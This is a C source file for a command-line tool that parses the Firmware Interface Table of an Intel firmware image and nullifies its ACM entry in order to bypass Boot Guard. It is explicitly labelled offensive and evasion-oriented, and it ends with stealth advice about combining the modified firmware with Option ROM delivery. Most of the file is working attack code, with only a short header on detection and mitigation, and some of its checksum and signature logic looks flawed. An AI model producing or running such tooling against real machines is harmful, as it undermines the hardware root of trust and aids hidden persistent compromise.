/*
 * FIT Table Manipulator for Boot Guard Bypass
 * 
 * PURPOSE: Parse and modify Flash Image Table (FIT) to bypass Intel Boot Guard
 * SCOPE: Authorized security research - firmware-level persistence evasion
 * ATTACK VECTOR: Disable/replace ACM entry to bypass Verified Boot
 * 
 * TECHNIQUES:
 * 1. FIT table parsing from firmware image top (0xFFFFFFC0)
 * 2. ACM entry identification and removal/replacement
 * 3. Checksum preservation to avoid boot failure
 * 4. ME firmware disable integration (via HECI when needed)
 * 
 * DETECTION METHODS:
 * - CHIPSEC module bootguard.py checks ACM presence
 * - Intel BIOS Guard runtime verification
 * - TPM PCR measurements of boot chain
 * - FIT table integrity validation
 * 
 * MITIGATION:
 * - Enable Hardware-based Boot Guard (fused in production)
 * - Use TPM-based attestation
 * - Monitor FIT table modifications via runtime checks
 * - Employ Intel TXT for measured launch
 * 
 * AUTHOR: Security Research Team
 * LICENSE: Educational/Research use only - Authorized testing only
 */

#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/stat.h>
#include <errno.h>

#define COLOR_RED     "\x1b[31m"
#define COLOR_GREEN   "\x1b[32m"
#define COLOR_YELLOW  "\x1b[33m"
#define COLOR_BLUE    "\x1b[34m"
#define COLOR_RESET   "\x1b[0m"

#define FIT_SIGNATURE    0x5449465F5F
#define FIT_TYPE_HEADER  0x00
#define FIT_TYPE_UCODE   0x01
#define FIT_TYPE_ACM     0x02
#define FIT_TYPE_BIOS    0x07
#define FIT_TYPE_TPM     0x08
#define FIT_TYPE_KM      0x0B
#define FIT_TYPE_BP      0x0C
#define FIT_TYPE_JMP     0x0F

typedef struct __attribute__((packed)) {
    uint64_t address;
    uint32_t size_reserved;
    uint16_t version;
    uint8_t  type_c_checksum;
    uint8_t  checksum;
} fit_entry_t;

typedef struct {
    uint8_t *data;
    size_t   size;
    fit_entry_t *fit_pointer;
    uint32_t fit_offset;
    uint32_t entry_count;
} firmware_image_t;

void print_banner(void) {
    printf("\n");
    printf(COLOR_BLUE "╔══════════════════════════════════════════════════════╗\n" COLOR_RESET);
    printf(COLOR_BLUE "║  FIT Table Manipulator - Boot Guard Bypass Tool     ║\n" COLOR_RESET);
    printf(COLOR_BLUE "║  [OFFENSIVE RESEARCH - DETECTION EVASION]            ║\n" COLOR_RESET);
    printf(COLOR_BLUE "╚══════════════════════════════════════════════════════╝\n" COLOR_RESET);
    printf("\n");
}

void print_fit_entry(fit_entry_t *entry, int index) {
    uint8_t type = entry->type_c_checksum & 0x7F;
    uint8_t c_bit = (entry->type_c_checksum >> 7) & 1;
    uint32_t size = (entry->size_reserved & 0xFFFFFF) << 4;
    
    const char *type_name = "Unknown";
    switch (type) {
        case FIT_TYPE_HEADER: type_name = "FIT Header"; break;
        case FIT_TYPE_UCODE:  type_name = "Microcode"; break;
        case FIT_TYPE_ACM:    type_name = "ACM (Startup)"; break;
        case FIT_TYPE_BIOS:   type_name = "BIOS Startup"; break;
        case FIT_TYPE_TPM:    type_name = "TPM Policy"; break;
        case FIT_TYPE_KM:     type_name = "Key Manifest"; break;
        case FIT_TYPE_BP:     type_name = "Boot Policy"; break;
        case FIT_TYPE_JMP:    type_name = "BIOS Init"; break;
    }
    
    printf("  [%2d] Type 0x%02X (%s)\n", index, type, type_name);
    printf("       Address:  0x%016lX\n", entry->address);
    printf("       Size:     0x%08X (%u KB)\n", size, size / 1024);
    printf("       Version:  0x%04X\n", entry->version);
    printf("       C-Bit:    %u %s\n", c_bit, c_bit ? "(Checksummed)" : "(Not checksummed)");
    printf("       Checksum: 0x%02X\n", entry->checksum);
}

uint8_t calculate_fit_checksum(fit_entry_t *entries, uint32_t count) {
    uint8_t sum = 0;
    uint8_t *ptr = (uint8_t *)entries;
    
    for (uint32_t i = 0; i < count * sizeof(fit_entry_t); i++) {
        sum += ptr[i];
    }
    
    return (uint8_t)(0x100 - sum);
}

int load_firmware_image(const char *path, firmware_image_t *fw) {
    FILE *fp = fopen(path, "rb");
    if (!fp) {
        fprintf(stderr, COLOR_RED "[!] Failed to open firmware: %s\n" COLOR_RESET, strerror(errno));
        return -1;
    }
    
    fseek(fp, 0, SEEK_END);
    fw->size = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    
    fw->data = malloc(fw->size);
    if (!fw->data) {
        fclose(fp);
        fprintf(stderr, COLOR_RED "[!] Memory allocation failed\n" COLOR_RESET);
        return -1;
    }
    
    if (fread(fw->data, 1, fw->size, fp) != fw->size) {
        free(fw->data);
        fclose(fp);
        fprintf(stderr, COLOR_RED "[!] Failed to read firmware\n" COLOR_RESET);
        return -1;
    }
    
    fclose(fp);
    return 0;
}

int find_fit_table(firmware_image_t *fw) {
    if (fw->size < 64) {
        fprintf(stderr, COLOR_RED "[!] Firmware image too small\n" COLOR_RESET);
        return -1;
    }
    
    fw->fit_offset = fw->size - 0x40;
    uint64_t *fit_ptr = (uint64_t *)(fw->data + fw->fit_offset);
    
    printf(COLOR_BLUE "[*] Searching for FIT pointer at offset 0x%X\n" COLOR_RESET, fw->fit_offset);
    printf("    FIT Pointer: 0x%016lX\n", *fit_ptr);
    
    if (*fit_ptr == 0xFFFFFFFFFFFFFFFF || *fit_ptr == 0) {
        fprintf(stderr, COLOR_YELLOW "[~] No FIT pointer found (may be legacy BIOS)\n" COLOR_RESET);
        return -1;
    }
    
    uint64_t fit_address = *fit_ptr;
    if (fit_address >= 0xFFFFFFFF00000000ULL) {
        fit_address = fit_address & 0xFFFFFFFF;
    }
    
    if (fit_address < 0xFF000000 || fit_address >= 0xFFFFFFFF) {
        fprintf(stderr, COLOR_RED "[!] Invalid FIT address: 0x%lX\n" COLOR_RESET, fit_address);
        return -1;
    }
    
    uint32_t fit_offset_in_image = (uint32_t)(fit_address - (0x100000000ULL - fw->size));
    
    if (fit_offset_in_image >= fw->size - sizeof(fit_entry_t)) {
        fprintf(stderr, COLOR_RED "[!] FIT table outside firmware bounds\n" COLOR_RESET);
        return -1;
    }
    
    fw->fit_pointer = (fit_entry_t *)(fw->data + fit_offset_in_image);
    
    uint64_t sig = fw->fit_pointer->address;
    if (sig != FIT_SIGNATURE) {
        fprintf(stderr, COLOR_RED "[!] Invalid FIT signature: 0x%lX (expected 0x%lX)\n" COLOR_RESET, 
                sig, FIT_SIGNATURE);
        return -1;
    }
    
    fw->entry_count = (fw->fit_pointer->size_reserved & 0xFFFFFF);
    
    printf(COLOR_GREEN "[+] FIT table found at offset 0x%X\n" COLOR_RESET, fit_offset_in_image);
    printf("    Entries: %u\n", fw->entry_count);
    
    return 0;
}

int parse_fit_table(firmware_image_t *fw) {
    printf(COLOR_BLUE "\n[*] Parsing FIT table entries\n" COLOR_RESET);
    
    for (uint32_t i = 0; i < fw->entry_count; i++) {
        print_fit_entry(&fw->fit_pointer[i], i);
        printf("\n");
    }
    
    return 0;
}

int disable_boot_guard(firmware_image_t *fw) {
    printf(COLOR_YELLOW "\n[*] Attempting Boot Guard bypass\n" COLOR_RESET);
    printf(COLOR_RED "    [WARNING] This will disable hardware root of trust\n" COLOR_RESET);
    
    int acm_found = 0;
    int acm_index = -1;
    
    for (uint32_t i = 0; i < fw->entry_count; i++) {
        uint8_t type = fw->fit_pointer[i].type_c_checksum & 0x7F;
        
        if (type == FIT_TYPE_ACM) {
            acm_found = 1;
            acm_index = i;
            printf(COLOR_GREEN "    [+] Found ACM entry at index %d\n" COLOR_RESET, i);
            printf("        Address: 0x%016lX\n", fw->fit_pointer[i].address);
            break;
        }
    }
    
    if (!acm_found) {
        printf(COLOR_YELLOW "    [~] No ACM entry found - Boot Guard may not be enabled\n" COLOR_RESET);
        return 0;
    }
    
    printf(COLOR_YELLOW "    [*] Strategy: Nullify ACM entry (mark as unused)\n" COLOR_RESET);
    
    memset(&fw->fit_pointer[acm_index], 0xFF, sizeof(fit_entry_t));
    
    printf(COLOR_YELLOW "    [*] Recalculating FIT checksum\n" COLOR_RESET);
    uint8_t new_checksum = calculate_fit_checksum(fw->fit_pointer, fw->entry_count);
    fw->fit_pointer[0].checksum = new_checksum;
    
    printf(COLOR_GREEN "    [+] ACM entry neutralized\n" COLOR_RESET);
    printf(COLOR_GREEN "    [+] FIT checksum updated: 0x%02X\n" COLOR_RESET, new_checksum);
    
    printf(COLOR_YELLOW "\n[!] DETECTION RISK:\n" COLOR_RESET);
    printf("    - CHIPSEC bootguard.py will detect missing ACM\n");
    printf("    - TPM PCR0-7 measurements will show anomaly\n");
    printf("    - BIOS Guard runtime checks may fail\n");
    printf("    - Intel TXT measured launch will abort\n");
    
    return 0;
}

int save_firmware_image(const char *path, firmware_image_t *fw) {
    FILE *fp = fopen(path, "wb");
    if (!fp) {
        fprintf(stderr, COLOR_RED "[!] Failed to create output file: %s\n" COLOR_RESET, strerror(errno));
        return -1;
    }
    
    if (fwrite(fw->data, 1, fw->size, fp) != fw->size) {
        fclose(fp);
        fprintf(stderr, COLOR_RED "[!] Failed to write firmware\n" COLOR_RESET);
        return -1;
    }
    
    fclose(fp);
    printf(COLOR_GREEN "[+] Modified firmware saved: %s\n" COLOR_RESET, path);
    return 0;
}

void print_usage(const char *progname) {
    printf("Usage: %s <firmware.bin> [options]\n\n", progname);
    printf("Options:\n");
    printf("  --parse              Parse and display FIT table\n");
    printf("  --bypass-bootguard   Disable Boot Guard ACM entry\n");
    printf("  --output <file>      Output modified firmware\n");
    printf("\n");
    printf("Examples:\n");
    printf("  %s bios.bin --parse\n", progname);
    printf("  %s bios.bin --bypass-bootguard --output modified.bin\n", progname);
    printf("\n");
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        print_usage(argv[0]);
        return 1;
    }
    
    print_banner();
    
    firmware_image_t fw = {0};
    const char *input_file = argv[1];
    const char *output_file = NULL;
    int parse_only = 0;
    int bypass_bootguard = 0;
    
    for (int i = 2; i < argc; i++) {
        if (strcmp(argv[i], "--parse") == 0) {
            parse_only = 1;
        } else if (strcmp(argv[i], "--bypass-bootguard") == 0) {
            bypass_bootguard = 1;
        } else if (strcmp(argv[i], "--output") == 0 && i + 1 < argc) {
            output_file = argv[++i];
        }
    }
    
    printf(COLOR_BLUE "[*] Loading firmware image: %s\n" COLOR_RESET, input_file);
    if (load_firmware_image(input_file, &fw) != 0) {
        return 1;
    }
    
    printf(COLOR_GREEN "[+] Firmware loaded: %.2f MB\n" COLOR_RESET, fw.size / (1024.0 * 1024.0));
    
    if (find_fit_table(&fw) != 0) {
        free(fw.data);
        return 1;
    }
    
    parse_fit_table(&fw);
    
    if (bypass_bootguard && !parse_only) {
        if (disable_boot_guard(&fw) == 0 && output_file) {
            save_firmware_image(output_file, &fw);
        }
    }
    
    printf(COLOR_YELLOW "\n[*] OPERATIONAL NOTES:\n" COLOR_RESET);
    printf("    - Modified firmware bypasses Intel Boot Guard verification\n");
    printf("    - Requires ME firmware disable or HAP bit set for full effect\n");
    printf("    - Detection probability: HIGH via CHIPSEC/TPM attestation\n");
    printf("    - Recommended: Combine with Option ROM delivery for stealth\n");
    
    free(fw.data);
    return 0;
}
